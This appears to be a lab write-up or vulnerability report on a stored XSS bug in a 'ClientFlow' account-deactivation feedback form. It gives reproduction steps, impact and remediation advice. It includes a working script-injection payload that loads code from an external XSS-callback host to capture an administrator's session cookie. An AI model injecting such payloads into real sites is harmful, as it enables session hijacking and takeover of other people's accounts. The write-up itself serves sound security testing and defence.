## Title
Stored XSS in ClientFlow Deactivation Feedback Form Leads to Admin Session Hijacking and Account Takeover

## OWASP - Vulnerability
OWASP Top 10 2025 - A05 Injection

## Description
A Stored Cross-Site Scripting (`XSS`) vulnerability exists in the account deactivation feedback form at `https://clientflow.pwnedbox.site/`. User input submitted through the feedback form is stored and rendered in the admin panel without context-aware output encoding. An authenticated attacker can submit an external script payload that fires when an administrator views the feedback, capturing the admin's `PHPSESSID` and allowing full admin account takeover.

## Vulnerable Endpoint
`https://clientflow.pwnedbox.site/`

## Payload Used
```
  '"><script src=https://xss.report/c/cybrnoob></script>
```

## POC / Steps to Reproduce
1. Interact with the interface at `https://clientflow.pwnedbox.site/` and create an account as shown below.
    <img width="960" height="540" alt="SCR-20261130-tfmb" src="https://github.com/user-attachments/assets/e1d1144b-1fbe-404f-9bee-6d68f8361421" />

2. Login into the lab and then find the `Deactivate account` button and observe the workflow that leads to the feedback form.
    <img width="960" height="540" alt="SCR-20261130-tfox" src="https://github.com/user-attachments/assets/0132d414-18b1-49fa-b1fd-847a2ebd6129" />

3. Input the payloads in the Feedback form and click submit.
    <img width="960" height="540" alt="SCR-20261130-tfxl" src="https://github.com/user-attachments/assets/5370c8ce-93a7-4fc8-b6cd-165604c6ab21" />

4. Login to the admin panel and view the submitted feedback to see if the payload is reflected in the source code.
    <img width="960" height="540" alt="SCR-20261130-tgcj" src="https://github.com/user-attachments/assets/4ffc2ca2-e659-4809-8a45-a35865bfc8e8" />
    <img width="960" height="540" alt="SCR-20261130-tgee" src="https://github.com/user-attachments/assets/927f74a2-4192-47a2-b442-9a9bbf736bbb" />

5. The payload includes a callback to the attacker controlled domain wherein the captured session content will be displayed.
    <img width="960" height="540" alt="SCR-20261130-tgkp" src="https://github.com/user-attachments/assets/9a8f92da-eb38-41e0-82c5-f33d01ec2b50" />

6. Using the `PHPSESSID` captured at the attacker controlled domain, try to login to the admin panel.
  - Here we open an incognito window and successfully login to the admin account using the captured cookie.
    <img width="960" height="540" alt="SCR-20261130-tgor" src="https://github.com/user-attachments/assets/e68d6e79-2abe-4f69-816e-eae8700ddbc8" />
    <img width="960" height="540" alt="SCR-20261130-tgrp" src="https://github.com/user-attachments/assets/a212d243-2d43-4d86-afd8-8d1de7cfd2ab" />

7. With the captured admin session, the attacker has full administrative access to the application, including viewing, modifying, or exfiltrating all stored content and any other data available to the admin role.

## Impact / Risk
1. An attacker can steal session cookies and impersonate any user who views the stored content.
2. Malicious script can display fake login forms, steal credentials, or perform administrative actions in the CMS origin.
3. The script can redirect users, alter page content, or perform actions on their behalf.

## Recommendation
1. Never trust any user input. Treat all parameters as untrusted.
2. Sanitize the input and remove HTML tags server-side instead of relying on a case-sensitive blocklist.
3. Apply context-aware HTML encoding on output so reflected input is rendered as text and never as executable markup.
4. For inline scripts, use JSON encoding plus HTML-safe escaping of <, >, &, ', and ".
5. Set the PHPSESSID cookie with HttpOnly, Secure, and SameSite=Strict/Lax so it cannot be read via JavaScript.
6. Use a vetted encoding library, add a restrictive Content Security Policy, and set HttpOnly and SameSite on session cookies as defense in depth.
